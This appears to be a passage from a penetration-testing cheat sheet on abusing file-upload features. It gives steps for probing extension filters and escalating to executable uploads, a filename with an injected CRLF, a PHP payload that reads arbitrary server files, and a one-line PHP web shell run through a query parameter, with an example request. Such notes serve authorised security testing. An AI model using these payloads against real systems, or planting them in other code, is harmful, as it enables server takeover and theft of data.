- Start testing for `.txt` to check how strict the filter actually is.
- If the `.txt` file upload is successful it means the file extension is trusted server side.
- Increase impact by trying to upload a `.html`, `.php`, `.jsp`, `.xml` file.
- If the filename is not validated this can allow to to overwrite critical files with the same name on the server.
- If the server is also vulnerable to path traversal the file can be uploaded to unanticipated locations.

`filename="malicious.jpg%0d%0a.html"`

Read arbitrary files from the server's filesystem:
```php
<?php echo file_get_contents('/path/to/target/file'); ?>
```
Versatile Web Shell:
```php
<?php echo system($_GET['command']); ?>
```
Pass an arbitrary system command via a query parameter as follows:
```http
GET /example/exploit.php?command=id HTTP/1.1
```